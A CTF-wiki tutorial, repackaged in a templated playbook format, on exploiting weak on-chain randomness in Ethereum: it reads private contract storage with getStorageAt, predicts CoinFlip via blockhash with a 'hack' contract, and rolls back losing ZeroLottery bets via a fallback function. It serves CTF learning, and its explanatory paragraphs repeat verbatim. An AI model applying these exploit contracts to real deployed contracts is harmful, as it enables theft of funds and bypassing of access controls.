# Randomness

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5D7D9BF4BDBC9BD`
> Repository: ctf-wiki/ctf-wiki
> Original path: docs/zh/docs/blockchain/ethereum/attacks/randomness.md
> Source: https://github.com/ctf-wiki/ctf-wiki/blob/22795492eff4b7ffa633a041db5302b03a9120d3/docs/zh/docs/blockchain/ethereum/attacks/randomness.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Wiki
**Difficulty:** 

## Description

合约使用外界未知的私有变量参与随机数生成。虽然变量是私有的，无法通过另一合约访问，但是变量储存进 storage 之后仍然是公开的。我们可以使用区块链浏览器（如 etherscan）观察 storage 变动情况，或者计算变量储存的位置并使用 Web3 的 api 获得私有变量值，然后计算得到随机数。

## Concept

合约使用外界未知的私有变量参与随机数生成。虽然变量是私有的，无法通过另一合约访问，但是变量储存进 storage 之后仍然是公开的。我们可以使用区块链浏览器（如 etherscan）观察 storage 变动情况，或者计算变量储存的位置并使用 Web3 的 api 获得私有变量值，然后计算得到随机数。

## Objective

Reproduce the documented solution for Randomness and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 例子
- 例子 (command 2)

## Phases

### analysis: 例子

直接使用 web3.eth.getStorageAt 确定参数调用即可

Documented artifact:
pragma solidity ^0.4.18;

contract Vault {
  bool public locked;
  bytes32 private password;

  function Vault(bytes32 _password) public {
    locked = true;
    password = <REDACTED_SECRET>;
  }

  function unlock(bytes32 _password) public {
    if (password == _password) {
      locked = false;
    }
  }
}

### analysis: 例子 (command 2)

直接使用 web3.eth.getStorageAt 确定参数调用即可

Documented artifact:
web3.eth.getStorageAt(ContractAddress, "1", function(x,y){console.info(y);})

### analysis: 例子

代码处理流程为： 获得上一块的 hash 值 判断与之前保存的 hash 值是否相等，相等则会退 根据 blockValue/FACTOR 的值判断为正或负，即通过 hash 的首位判断 以太坊区块链上的所有交易都是确定性的状态转换操作，每笔交易都会改变以太坊生态系统的全球状态，并且是以一种可计算的方式进行，这意味着其没有任何的不确定性。所以在区块链生态系统内，不存在熵或随机性的来源。如果使用可以被挖矿的矿工所控制的变量，如区块哈希值，时间戳，区块高低或是 Gas 上限等作为随机数的熵源，产生的随机数并不安全。 所以编写如下攻击脚本，调用 10 次 exploit() 即可

```solidity
pragma solidity ^0.4.18;

import 'openzeppelin-solidity/contracts/math/SafeMath.sol';

contract CoinFlip {

  using SafeMath for uint256;
  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  function CoinFlip() public {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(block.blockhash(block.number.sub(1)));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue.div(FACTOR);
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}
```

### analysis: 例子 (command 2)

代码处理流程为： 获得上一块的 hash 值 判断与之前保存的 hash 值是否相等，相等则会退 根据 blockValue/FACTOR 的值判断为正或负，即通过 hash 的首位判断 以太坊区块链上的所有交易都是确定性的状态转换操作，每笔交易都会改变以太坊生态系统的全球状态，并且是以一种可计算的方式进行，这意味着其没有任何的不确定性。所以在区块链生态系统内，不存在熵或随机性的来源。如果使用可以被挖矿的矿工所控制的变量，如区块哈希值，时间戳，区块高低或是 Gas 上限等作为随机数的熵源，产生的随机数并不安全。 所以编写如下攻击脚本，调用 10 次 exploit() 即可

Documented artifact:
pragma solidity ^0.4.18;

contract CoinFlip {
  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  function CoinFlip() public {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(block.blockhash(block.number-1));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}

contract hack{
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
  
  address instance_address = ContractAddress;
  CoinFlip c = CoinFlip(instance_address);
  
  function exploit() public {
    uint256 blockValue = uint256(block.blockhash(block.number-1));
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    c.flip(side);
  }
}

### analysis: 例子

这里以 0ctf 2018 ZeroLottery 为例，部分关键代码如下。其中 n 为随机数，并且省略了其生成方式，但我们知道它的范围是 0 至 7。 可以观察到题目合约在我们猜对或猜错时收费不同，分别为 1 ether 或 0.5 ether ，我们猜数时多给的钱会转账还给我们。结合智能合约收到转账时会调用 fallback 函数的知识点，假设每次使用 2 ether 去猜数，如果 fallback 函数收到 1.5 ether 就回滚。我们可以固定一个数字一直猜，只有猜对的交易才会被确认。 并不是所有题目都涉及转账操作，但是通常都会有一个变量象征着正确次数等，ZeroLottery 中就有 balanceOf[msg.sender] 在猜对时会增加，猜错时清零，也可以通过它判断是否猜对。 以上两种方法都是选定一个数字重复猜测，在本题八分之一的概率之下猜对五次获胜，需要大约 40 笔交易才能完成。由于同一个区块中产生的随机数往往相同，我们可以稍作改进，在每个区块中将所有八种可能都猜测一遍，其中必定包含正确的数字。进一步，如果在单笔交易中连续猜五次，那么只需要有一笔交易成功确认就可以

Documented artifact:
contract ZeroLottery {
    ...
    mapping (address => uint256) public balanceOf;
    ...
    function bet(uint guess) public payable {
        require(msg.value > 1 ether);
        require(balanceOf[msg.sender] > 0);

        uint n = ...;

        if (guess != n) {
            balanceOf[msg.sender] = 0;
            // charge 0.5 ether for failure
            msg.sender.transfer(msg.value - 0.5 ether);
            return;
        }

        // charge 1 ether for success
        msg.sender.transfer(msg.value - 1 ether);
        balanceOf[msg.sender] = balanceOf[msg.sender] + 100;
    }
    ...
}

### analysis: 例子 (command 2)

这里以 0ctf 2018 ZeroLottery 为例，部分关键代码如下。其中 n 为随机数，并且省略了其生成方式，但我们知道它的范围是 0 至 7。 可以观察到题目合约在我们猜对或猜错时收费不同，分别为 1 ether 或 0.5 ether ，我们猜数时多给的钱会转账还给我们。结合智能合约收到转账时会调用 fallback 函数的知识点，假设每次使用 2 ether 去猜数，如果 fallback 函数收到 1.5 ether 就回滚。我们可以固定一个数字一直猜，只有猜对的交易才会被确认。 并不是所有题目都涉及转账操作，但是通常都会有一个变量象征着正确次数等，ZeroLottery 中就有 balanceOf[msg.sender] 在猜对时会增加，猜错时清零，也可以通过它判断是否猜对。 以上两种方法都是选定一个数字重复猜测，在本题八分之一的概率之下猜对五次获胜，需要大约 40 笔交易才能完成。由于同一个区块中产生的随机数往往相同，我们可以稍作改进，在每个区块中将所有八种可能都猜测一遍，其中必定包含正确的数字。进一步，如果在单笔交易中连续猜五次，那么只需要有一笔交易成功确认就可以

Documented artifact:
function guess() public {
    task.bet.value(2 ether)(1);
}
function () public payable {
    require(msg.value != 1.5 ether);
}

### analysis: 例子 (command 3)

这里以 0ctf 2018 ZeroLottery 为例，部分关键代码如下。其中 n 为随机数，并且省略了其生成方式，但我们知道它的范围是 0 至 7。 可以观察到题目合约在我们猜对或猜错时收费不同，分别为 1 ether 或 0.5 ether ，我们猜数时多给的钱会转账还给我们。结合智能合约收到转账时会调用 fallback 函数的知识点，假设每次使用 2 ether 去猜数，如果 fallback 函数收到 1.5 ether 就回滚。我们可以固定一个数字一直猜，只有猜对的交易才会被确认。 并不是所有题目都涉及转账操作，但是通常都会有一个变量象征着正确次数等，ZeroLottery 中就有 balanceOf[msg.sender] 在猜对时会增加，猜错时清零，也可以通过它判断是否猜对。 以上两种方法都是选定一个数字重复猜测，在本题八分之一的概率之下猜对五次获胜，需要大约 40 笔交易才能完成。由于同一个区块中产生的随机数往往相同，我们可以稍作改进，在每个区块中将所有八种可能都猜测一遍，其中必定包含正确的数字。进一步，如果在单笔交易中连续猜五次，那么只需要有一笔交易成功确认就可以

Documented artifact:
function guess() public {
    task.bet.value(2 ether)(1);
    require(task.balanceOf(this));
}

## Source

- Repository: `ctf-wiki/ctf-wiki`
- Path: `docs/zh/docs/blockchain/ethereum/attacks/randomness.md`
- Commit: `22795492eff4b7ffa633a041db5302b03a9120d3`
- URL: https://github.com/ctf-wiki/ctf-wiki/blob/22795492eff4b7ffa633a041db5302b03a9120d3/docs/zh/docs/blockchain/ethereum/attacks/randomness.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
